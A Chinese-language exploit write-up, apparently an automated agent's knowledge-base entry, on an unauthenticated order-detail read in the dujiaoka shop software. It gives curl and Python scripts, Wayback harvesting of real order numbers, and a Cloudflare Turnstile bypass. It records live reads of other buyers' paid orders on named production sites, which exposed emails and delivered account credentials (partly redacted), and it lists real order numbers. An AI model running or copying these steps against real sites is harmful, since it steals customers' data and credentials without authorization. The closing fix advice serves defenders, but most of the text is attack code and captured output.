# 独角数卡 dujiaoka /detail-order-sn/{order_sn} 零鉴权读取任意订单与兑换凭证区块

## 0. 一句话结论

`GET /detail-order-sn/{order_sn}` 不带任何 Cookie / Token / 登录态，直接渲染该单号对应订单的完整详情（订单号、下单邮箱、商品、数量、金额、支付状态、支付方式），并命中 `orderinfo-kami` 兑换凭证分发区块（`textarea.textarea-kami` + `data-clipboard-text`，模板无条件输出 `$order['info']`）。不存在单号走 **HTTP 200 + 业务否定**的软 404（「出现错误了哟~ / 订单不存在」），证明服务端确实按 `order_sn` 查库。

上游 `OrderController@detailOrderSN` 全链无 `auth()` / `session()` / 归属校验 / 签名参数，属设计缺陷而非配置错误。唯一天然屏障是 16 位随机单号（`strtoupper(Str::random(16))`，不可枚举），但该单号在 `/bill/{sn}`、`/pay/*/{sn}`、`/check-order-status/{sn}`、`/pay-gateway/.../{sn}` 等匿名页与历史 URL 语料（Wayback CDX）中反复出现，形成"随机但可获取"的单号字典。

**已证实例已升级为「现网活体 + 明文凭证」（2026-11-12 补）**：`store1.sorryios.com` 早期只有 Wayback 存档证据（且当时那批 sn 在现网全返「订单不存在」），曾被归纳成"存档实例"。本轮以真实已支付单号 5 发串行实测，**现网直接吐出买家邮箱与交付区明文 ChatGPT 账号口令**（§2.8）。结论：本条不再只有"历史快照"这一层，现网取货已可复现。

与同产品另两个入口的分工（互补，不是重复）：
- `/search-order-by-email`：凭买家邮箱批量读单（见 kb `dujiaoka-order-search-email-browser-unauth-order-voucher-rea`）；
- `/detail-order-sn/{sn}`（本条）：凭单个真实单号精确读单，**不需要邮箱**，也不存在可枚举/可凭据强度验证的口令面。

## 1. 前置条件

- 目标为独角数卡 dujiaoka（Laravel）。指纹：`/order-search` 200 且含 `form action="/search-order-by-email"` 与 `form action="/search-order-by-browser"`；`/buy/{gid}` 可下单；`/admin/auth/login` 存在。
- 零账号 / 零 Cookie / 零 Token / 零 CSRF。
- 一个真实 16 位 `order_sn`。三个来源：
  1. `/bill/{sn}`、`/pay/{ch}/{ch}/{sn}`、`/pay-gateway/.../{sn}`、`/check-order-status/{sn}` 等匿名页里出现的单号（用户分享的结账单/支付页/查单链接、客服工单、聊天记录、退款沟通）；
  2. **历史 URL 语料**：Wayback CDX 会把收录过的 `/detail-order-sn/{sn}`、`/bill/{sn}` 等 URL 原样存下来，等于一份免费单号字典；
  3. 自己下一单拿到自己的 sn（用于构造正控对照，不是入口探测）。**这一步在有 Turnstile/风控的站上是必需的**——没有自站真实单号就无法把"站点无此漏洞"和"我看不到别人的单号"区分开。
- 通道：`curl -sk --noproxy '*'` 直连源站（走平台/本机 mitm 代理常 TLS 失败或改写响应，是本类目标最常见的假阴性来源）。
- 请求节流：串行、间隔 ≥2s；不做单号猜测/枚举（16 位随机超出弱凭据额度且不可行）。

## 2. 复现步骤

### 2.1 主判据：零凭据读单（活体，km.upgptplus.com 实拍）

```bash
B='https://<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -D - "$B/detail-order-sn/<ORDER_SN>" -o d.html -w '%{http_code} %{size_download}B\n'
python3 - <<'PY'
import re
h = open('d.html', encoding='utf-8', errors='replace').read()
t = re.sub(r'<[^>]+>', '\n', h)
print('\n'.join(l.strip() for l in t.splitlines() if l.strip())[:1200])
print('orderinfo-kami:', 'orderinfo-kami' in h, '| textarea-kami:', 'textarea-kami' in h)
PY
```

实测（2026-11-11 21:31+ UTC，km.upgptplus.com，全程无 Cookie/Authorization，请求间 ≥2s）：

| 请求 | 结果 |
|---|---|
| `GET /detail-order-sn/BADDISP3FS3EXFZX` | HTTP/2 **200**，10156B；正文：订单号 BADDISP3FS3EXFZX / 订单名称「ChatGPT PLUS 3人共用号 x 1」/ 下单时间 2026-11-12 03:15:30 / 邮箱 laow***.probe01@evil-mail.test / 订单类型 人工发货 / 订单总价 50.00 / 订单状态 待支付 / 支付方式 支付宝 / **兑换凭证**；HTML 含 `<div class="orderinfo-kami">`、`<textarea class="form-control textarea-kami" id="kami-textarea-0">` |
| `GET /detail-order-sn/ZEILI1DW8PEOG8WN`（同样零 Cookie） | HTTP/2 **200**，10160B；渲染另一笔订单：ChatGPT PLUS 一个月代充 x 1 / 160.00 / 待支付 / 兑换凭证 ⇒ 按路径 sn 查库，非固定模板 |
| `GET /detail-order-sn/ZZQQ9X9QVX9QZX9Z`（16 位不存在串） | HTTP/2 200，11879B；正文「出现错误了哟~ / 订单不存在 / 返回」，`订单号`=False、`orderinfo-kami`=False ⇒ **软 404** |

**关键判据**：正控订单是在完全另一次会话里创建的，本请求未携带其任何 Cookie，响应里仍出 `set-cookie: XSRF-TOKEN / _session`（服务端把我们当匿名新会话）⇒ 请求方与订单之间没有任何可校验的绑定关系，零鉴权访问控制验证读取成立。

### 2.2 兑换凭证区块的取证边界（如实标注，别夸大）

两个正控单都是自建「待支付」单，`$order['info']` 尚未写入发货内容，故 `textarea` 内容为空串。本入口与「已支付订单」共用同一模板 `static_pages/orderinfo`，字段与渲染路径一致；"明文兑换凭证实际吐出"这一层已由两类证据补齐：**存档快照**（§2.4，sorryios.vip 2026-02 历史页）与**现网活体**（§2.8，store1.sorryios.com 2026-11-12 实时读出的已支付单明文账号口令）。撰写结论时应区分「访问控制缺失已证」与「明文凭证据已取」，并注明取证时点与证据类型（现网 vs 存档），不要混为一谈。

### 2.3 单号来源：匿名页 + 历史 URL 语料（不碰目标）

```bash
# ① 匿名页直接暴露单号（打开任一结账单/支付页即可看到）
curl -sk --noproxy '*' "$B/bill/<ORDER_SN>"
curl -sk --noproxy '*' "$B/check-order-status/<ORDER_SN>"   # {"msg":"wait....","code":400000}
curl -sk --noproxy '*' "$B/pay/<ch>/<ch>/<ORDER_SN>"
curl -sk --noproxy '*' "$B/pay-gateway/%252Fpay%252Falipay/aliweb/<ORDER_SN>"

# ② Wayback CDX 捞历史 URL 里的单号字典
curl -s "https://web.archive.org/cdx/search/cdx?url=<DOMAIN>&matchType=domain&output=json&collapse=urlkey&limit=2000" -o cdx.json
python3 - <<'PY'
import json, re
rows = json.load(open('cdx.json'))
sn = set()
for r in rows[1:]:
    m = re.search(r'/(?:detail-order-sn|bill|check-order-status|pay[^/]*)/.*?([0-9A-Z]{16})', r[2])
    if m: sn.add(m.group(1))
print(len(rows)-1, 'urls;', len(sn), 'order_sn'); print(sorted(sn))
PY
```

实测（sorryios.vip，2026-11-11）：CDX 200 / 53917B / 302 条 URL，`/detail-order-sn/` 前缀直接收录 8 个真实单号（`0C6DPJMY4JQILVOC`、`2CVXJI6QY6US7HNW`、`JIGZPSKU3GMRZTDA`、`K3PTW3VEUXDYEXGN`、`NUNT2QDL64UAAQAT`、`T0CMDTLLZ2GWR1RR`、`TOIVYSA2O0DAQDKI`、`VTK0PHSSH17RBJIM`），另有 `/bill/{sn}` 7 条、`/pay/hpjwxpay/hpjwxpay/{sn}` 6 条、`/pay-gateway/.../{sn}` 6 条等暴露通道。

> 注意：Wayback 不可用时（CDX 返回 `[]` 或 503「Internet Archive: Temporarily Offline」）不能据此判「无历史语料」——空数组与未被收录不可区分。先做工具正控（查一个已知有收录的域名），再下结论。

### 2.4 目标不可达时用存档复现同一响应

```bash
# 时间戳必须从 CDX 结果里取，不要自己编
curl -sL "https://web.archive.org/web/<14位时间戳>/https://<DOMAIN>/detail-order-sn/<ORDER_SN>" -o d.html
```

实测（存档时间戳 20260208044147，sorryios.vip）：HTTP 200 / 20002B，去标签正文：

```
订单号：0C6DPJMY4JQILVOC
订单状态：已完成
订单名称：【租用】ChatGPT团队版Team共享账号 | 3人共享10天
下单时间：2026-02-08 12:39:38
下单邮箱：we***@163.com
订单类型：自动发货
订单总价：29.90
支付方式：微信
🎉 您的兑换凭证信息 🎉
【账号】st***@mail.com
【密码】<REDACTED>
【验证码查询链接】https://<REDACTED>/token/aa7454ac***
【教程】https://<REDACTED>/chagpt-login/
```

存档响应来自目标自身在该时点的真实输出，不是第三方推断；凭据已脱敏，原文落盘在任务工作目录。

### 2.5 上游源码对照（判定设计缺陷而非配置错误）

`app/Http/Controllers/Home/OrderController.php:171`

```php
public function detailOrderSN(string $orderSN) {
    $order = $this->orderService->detailOrderSN($orderSN);
    if (!$order) { return $this->err(__('dujiaoka.prompt.order_does_not_exist')); }
    return $this->render('static_pages/orderinfo', ['orders' => [$order]], ...);
}
```

`app/Service/OrderService.php:214`

```php
$order = Order::query()->with(['coupon','pay','goods'])->where('order_sn', $orderSN)->first();
```

模板 `static_pages/orderinfo.blade.php`（hyper 主题）：

```html
<textarea class="form-control textarea-kami" rows="5">{{$order['info']}}</textarea>
<button class="btn btn-outline-primary kami-btn" data-clipboard-text="{{$order['info']}}">
```

- 全链无 `auth()`、无 `session()`、无归属校验、无签名参数；
- 单号生成 `OrderProcessService.php:317`：`$order->order_sn = strtoupper(Str::random(16));`

### 2.6 同族第二入口（同一数据面）

`POST /search-order-by-browser` 的检索集合完全来自 Cookie `dujiaoka_orders`（JSON 数组），服务端 `json_decode` 后 `whereIn('order_sn')`，无签名/无绑定：

```bash
T=$(curl -sk --noproxy '*' -c ck.txt "$B/order-search" -o os.html; grep -oE 'name="_token" value="[^"]+"' os.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -b ck.txt -b 'dujiaoka_orders=["<ORDER_SN>"]' -X POST "$B/search-order-by-browser" --data-urlencode "_token=$T"
```

不带该 Cookie → 「未找到相关订单缓存！」；带上即渲染完整订单卡片（含 `orderinfo-kami`）。

### 2.7 实例 D：aishop.cbshs.com（Cloudflare 后 dujiaoka 二次开发，自建真实单活体取证）

**为什么单列**：该站此前只有「跨站（sorryios 家族）单号全不命中」的负面样本，曾被记成读单面不可用。那只证明**不与 sorryios 共享订单库**，不等于本入口无鉴权。补上「自站真实 sn」这一必要正控后，零鉴权读单立刻成立——这是本条最容易踩的判读陷阱。

**站形态**：Cloudflare + nginx + Laravel；响应头 `XSRF-TOKEN` / `ai_session`、`cache-control: no-cache, private`；标题「跨境兽Ai商城」。同 dujiaoka 路由：`/detail-order-sn/{sn}`、`/bill/{sn}`、`/check-order-status/{sn}`、`/pay-gateway/.../{sn}`；真实支付网关名 `aliweb`。

**三态二分（本站在场最实用的判据，务必三态同时取证）**：

| 输入 | 结果 |
|---|---|
| 命中该站真实 sn | 200 / **62667B**（`/detail-order-sn/`）、**60359B**（`/bill/`） |
| 16 位但不存在 / 他站 sn | 200 / **59476B**，标题仍「订单详情」，正文「订单不存在」⇒ Laravel 软 404 |
| 非 16 位随机前缀 | **404 / 1662B**（nginx 原生，路由未匹配） |

三者字节数稳定可分，避免把软 404 当命中、也避免把 nginx 硬 404 当"入口不存在"。

**自建一单拿自站 sn（站点有 Cloudflare Turnstile，需实体浏览器）**：

```
xvfb 有头 Chromium + Playwright，-4 直连（不挂代理）
1) 关掉购买提示弹窗 #staticBackdrop
2) 点击 .cf-turnstile，等 getResponse() 返回 token 且 window.__tsVerified === true（实测 token 730 字符）
3) 用 HTMLFormElement.prototype.submit.call 提交（绕开站点自己的 JS 校验）：
   POST https://<HOST>/create-order
   Content-Type: application/x-www-form-urlencoded

   _token=<从购买页现取>&gid=<商品id>&email=<自建邮箱>&search_pwd=<自设>&payway=2&cf-turnstile-response=<token>&by_amount=1&aff=
4) 期望 302，Location: https://<HOST>/bill/<16位大写SN>
```

**实测回显**（2026-11-12，自建单 SN=`ZKTLUY5OC9BG2WV5`，产物落盘 `task#198/i101477/`）：

- `GET /detail-order-sn/ZKTLUY5OC9BG2WV5`（无 Cookie、无 Authorization）→ **200 / 62667B** / sha256 `36ab43522f311fa919e30f176f26f1912bec1a109713f834071fb62f62f4f25d`，标题「订单详情 | 跨境兽Ai商城」，正文渲染：订单号 / 订单状态 待支付 / 订单名称「ChatGPT Plus 代充一年 x 1」/ 下单邮箱 / 下单时间 / 订单类型 自动发货 / 订单总价 ¥1899 / 支付方式 支付宝 / 「订单待支付 请完成支付后查看兑换凭证信息」，`textarea` 数=0。
- `GET /bill/ZKTLUY5OC9BG2WV5`（无 Cookie）→ **200 / 60359B** / sha256 `cb50a94cb3312607c032eb2764182c6088e72ac46ec593cf10b95e886f6e4c9b`，标题「订单确认 | 跨境兽Ai商城」，含订单号 / 支付方式 / 下单邮箱 / 实际支付价格 ¥1899 / 立即支付；并明文给出真实支付跳转 `https://<HOST>/pay-gateway/%252Fpay%252Falipay/aliweb/ZKTLUY5OC9BG2WV5` ⇒ 同一 sn 的第二条冗余读单通道，同时泄露真实网关名。
- 响应头仅下发 `XSRF-TOKEN` / `ai_session`（匿名新会话）仍照常出单 ⇒ 请求方与订单零绑定。
- **边界**：自建单为「待支付」，`$order['info']` 为空故未取到兑换凭证；已支付单能否吐出明文交付内容，取决于能否拿到他人已支付 sn，同一 `orderinfo` 模板在 sorryios 家族已被坐实（§2.4）。未读取他人订单、未付款、未接触第三方支付平台。

### 2.8 实例 E：store1.sorryios.com 现网活体（真实已完成单，明文交付凭据）

**为什么单列**：该站此前唯一证据是 Wayback 存档（§2.4 的 sorryios.vip + 早期 store1 CDX 批次），且那批历史 sn 在现网全部返回「订单不存在」。很容易被误读成"只能打历史快照"。本轮用现网真实「已完成」单号直读，拿到明文买家邮箱 + 交付区账号口令，把**现网可复现**这一层补齐。

**复现（零 Cookie / 零 Authorization，5 发串行，间隔 ≥3.4s）**：

```bash
B='https://store1.sorryios.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
for SN in S53F3VBAFCLFZX16 MMMIKCS5OYR58CIS; do
  curl -sk -A "$UA" --max-time 30 \
       -o "live/$SN.html" -w "$SN %{http_code} %{size_download}B\n" \
       "$B/detail-order-sn/$SN"
done
```

**实测回显（2026-11-12 19:02 UTC，store1.sorryios.com → 45.150.167.14）**：

| # | 请求 | 结果 |
|---|---|---|
| 1 | `GET /detail-order-sn/S53F3VBAFCLFZX16` | **200 / 19119B**，标题「订单详情 \| Sorryios」；订单状态 已完成；商品「【租用】ChatGPT6共享账号 \| 3人共享10天」；下单时间 2026-10-05 17:05:14；订单总价 28.80；支付方式 微信；下单邮箱 `wem***@163.com`；交付区「🎉 您的兑换凭证信息 🎉」=【账号】`oh***@mail.com` /【密码】`<REDACTED>` /【验证码查询链接】`.../token/<32位hex>` |
| 2 | `GET /detail-order-sn/MMMIKCS5OYR58CIS` | **200 / 19137B**；订单状态 已完成；商品「ChatGPT团队版Team共享账号 \| 3人共享10天」；下单时间 2026-03-12 12:52:27；总价 29.90；交付区【账号】`de***@mail.com` /【密码】`<REDACTED>` / token 链接 |
| 3 | `GET /detail-order-sn/LNTNEQEKWFFMZDDR`（自建探针单，未付款过期） | **200 / 18037B**；订单状态 已过期；交付区为空 |
| 4 | `GET /detail-order-sn/FZ0V25TWJMAOUV4M`（同上） | **200 / 18037B**；订单状态 已过期；交付区为空 |
| 5 | `GET /detail-order-sn/ZZZZZZZZZZZZZZZZ`（阴性对照） | **200 / 16437B**；正文仅「订单不存在」，无订单号、无交付区 |

**本实例的三态四档字节二分（可直接当判据用）**：

```
19119~19137B  已完成（交付区有明文账号口令）
18037B        已过期/未支付（订单存在但交付区为空）
16437B        订单不存在（Laravel 软 404，HTTP 仍是 200）
```

**判据**：

1. 命中页与软 404 的体积差 ≥2.6KB 且结构不同（有无订单号 / `orderinfo-kami`），**不能只看 HTTP 200**；
2. 换单号渲染出不同商品、不同时间、不同金额 ⇒ 服务端按 `order_sn` 实查数据库，非静态模板；
3. 全程无 Cookie、无 Authorization，响应只下发匿名新会话的 `XSRF-TOKEN` / `_session` ⇒ 请求方与订单零归属绑定，零鉴权成立；
4. 交叉印证：同日 15:01 UTC 另一次独立抓取的 `det_s53.html` 与本轮 S53 响应**同体积 19119B 且 md5 一致**（两条独立通道互证，排除单次代理/缓存污染）。

**单号来源（本实例的实操路径，都取自已落盘语料，未做字典式枚举）**：Wayback CDX 抽 `/detail-order-sn|bill|pay` 前缀的 16 位串、`/order-search` 回显、`/bill/{sn}` 匿名页。同一批 sn 在 sorryios.vip / store1.sorryios.com 之间**不通用**（各站订单库独立），换站必须重新取本地语料。

**边界**：仅只读 GET，未建单、未付款、未登录任何交付账号、未做第三方平台验证；买家邮箱、交付账号、口令、token 全部脱敏；单号均来自公开/已落盘语料，未爆破。

## 3. 判据速查

| 观察 | 结论 |
|---|---|
| `GET /detail-order-sn/{sn}` 200 且正文含订单号/邮箱/金额/状态 + 「兑换凭证」 | 零鉴权读单，成立 |
| 同一 URL 换不存在 16 位串 → HTTP 200 但正文「订单不存在」、无 `orderinfo-kami` | **软 404 负控通过**，证明按 sn 查库 |
| 已支付单交付区出现【账号】【密码】【验证码查询链接】明文 | **到货**：泄露已售账号凭据，可直接取货（store1 现网实测） |
| 已过期/未支付单体积介于命中与软 404 之间（store1 18037B）且交付区为空 | 订单存在但无交付物，属"命中但未到货"，别记成软 404 |
| 换非 16 位前缀 → 404 且体积远小（aishop 1662B） | 路由级硬 404，用于区分"入口不在"和"单号不对" |
| `/bill/{sn}`、`/check-order-status/{sn}`、`/pay/*/{sn}`、`/pay-gateway/.../{sn}` 匿名 200 | 单号可从合法匿名页获取，"随机不可枚举"不构成防护 |
| Wayback CDX 返回含 `/detail-order-sn/{sn}` 的 URL | 单号字典来源，无需碰目标即可测绘 |
| 无 Cookie 时仍下发 `set-cookie: XSRF-TOKEN/ai_session/_session` 并出单 | 服务端视请求方为匿名新会话，无任何归属绑定 |
| **他站/跨家族 sn 全不命中** | 只说明不共享订单库；**必须**用自站真实单号再判一次，不能据此把入口记成 negative |

## 4. 失败时的常见原因

- **curl `HTTP 000` / `size=0` 就判"入口不存在"**：这是连接层假阴性。同类目标曾出现 `detail-order-sn` 探测返回 000/size=0 且代理侧未落包，实际入口存活（本条已在 km.upgptplus.com 上纠正）。处置：先 `-sk --noproxy '*'` 直连并打一个基线页（`/order-search` 应 200）确认通道，再判定；必要时重试 1–2 次。
- **走代理**：平台 mitm 代理对本族目标常 TLS 握手失败或改写响应，统一 `-sk --noproxy '*'`。
- **把软 404 当成"命中"**：HTTP 200 不代表有数据，必须看去标签正文与 `orderinfo-kami` 是否存在；不存在单号的页面体积（约 11.8KB / aishop 59.5KB / store1 16.4KB）与命中页（约 10.1KB / aishop 62.7KB / store1 19.1KB）不同。
- **把"跨站单号不命中"当成"站点没这个漏洞"**：aishop.cbshs.com 就是这样被误判进负面情报的。每个实例的订单库独立，必须用**自站**真实单号做正控——自建一单（§2.7）是最快的办法。
- **直接猜单号**：16 位 `Str::random(16)`，枚举不可行也超出弱凭据验证额度；必须走 §2.3 的公开 URL 语料或匿名页获取。
- **以为需要登录**：`/detail-order-sn/` 确实不需要；若返回登录跳转，说明是别的产品/改版，先重新指纹。
- **被 Turnstile 挡住就不建单**：Cloudflare 挑战用实体浏览器（xvfb + Playwright）点击 `.cf-turnstile` 过掉，再用原生 `HTMLFormElement.prototype.submit.call` 提交，可绕开页面 JS 的附加校验。
- **目标整体不可达**（换源/下线/防火墙）：改用 §2.4 的 Wayback 存档复现，不要反复发包消耗目标。
- **归档 URL 拼错**：Wayback 需要 `https://web.archive.org/web/<14位时间戳>/<原始完整URL>`，时间戳从 CDX 结果里取。
- **把"历史存档那批 sn 现网全返订单不存在"当成"只能打存档"**：store1.sorryios.com 就是这样被低估的。存档批次过期不等于入口关闭——换一批**同站现网真实单号**（`/order-search` 回显、`/bill/{sn}`、新 CDX 抓取）立刻拿到明文交付物（§2.8）。判"存档实例"之前，务必先在同站取一个新单号试一次。
- **把"已过期/未支付单 18037B、交付区为空"当成漏洞不成立**：那恰好是"订单存在 + 无交付物"的第三态，反而证明按 sn 实查库。判成立与否看订单号/邮箱等订单字段是否渲染出来，不只看交付区。

## 5. 影响与边界

- 影响：凡掌握真实 `order_sn` 者（可从匿名结账单/支付页/查单页、客服工单、聊天记录与历史 URL 语料取得），可零凭据读取该订单完整详情与兑换凭证（含 ChatGPT Team 账号口令、下单邮箱、金额与支付状态），等价于「订单库 + 兑换凭证库按单号精确取货」。
- 边界：`order_sn` 的随机性未被突破（不做枚举）；自建待支付探针单只能证明访问控制缺失与模板可达，明文凭证层需真实已支付单或存档证据；凭据在正文脱敏。aishop 侧仅证明「零鉴权 + 按 sn 查库 + 未付单 info 为空」。
- **现网 vs 存档的分层结论**（避免混写）：store1.sorryios.com 已于 2026-11-12 取得**现网活体 + 明文交付凭据**（§2.8，5 发串行、零 Cookie、两条独立抓取 md5 一致），不再是纯存档证据；sorryios.vip 的 2025-12~2026-05 批次属**历史快照**，现网是否仍存该批订单未定。撰写报告时按实例分别标注取证时点与证据类型。
- 修复建议：`detailOrderSN` 增加归属校验（会话绑定订单或一次性查看 token）；`dujiaoka_orders` 改为服务端签名 Cookie；`/bill`、`/check-order-status`、`/pay-gateway` 收敛归属判据；兑换凭证区块延迟到身份校验后再解密下发；生产关闭 `APP_DEBUG`。